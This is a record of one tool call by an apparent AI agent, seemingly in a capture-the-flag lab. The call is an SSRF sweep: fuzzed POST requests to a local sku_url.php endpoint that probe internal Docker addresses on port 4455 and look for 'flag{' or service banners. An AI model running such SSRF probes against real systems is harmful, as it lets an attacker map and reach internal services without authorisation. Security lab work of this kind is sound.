# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":8,"form":{"url":"http://{{params(h)}}:4455/"},"fuzztag":true,"max-body-size":400,"max-requests":40,"method":"POST","regexp-match":"Connection refused|Invalid port|SKU Model Service|flag\\{|404 Not Found|getaddrinfo","timeout":4,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"h":["172.18.0.4","172.18.0.5","172.18.0.6","172.18.0.7","172.18.0.8","172.18.0.9","172.18.0.10","172.18.0.11","172.18.0.12","172.18.0.13","172.18.0.14","172.18.0.15","172.18.0.16","172.18.0.17","172.18.0.18","172.18.0.19","172.18.0.20","172.17.0.3","172.17.0.4","172.17.0.5","172.17.0.6","172.17.0.7","172.17.0.8","172.17.0.9","172.17.0.10"]}},"identifier":"sweep_172_18_and_172_17"}
```

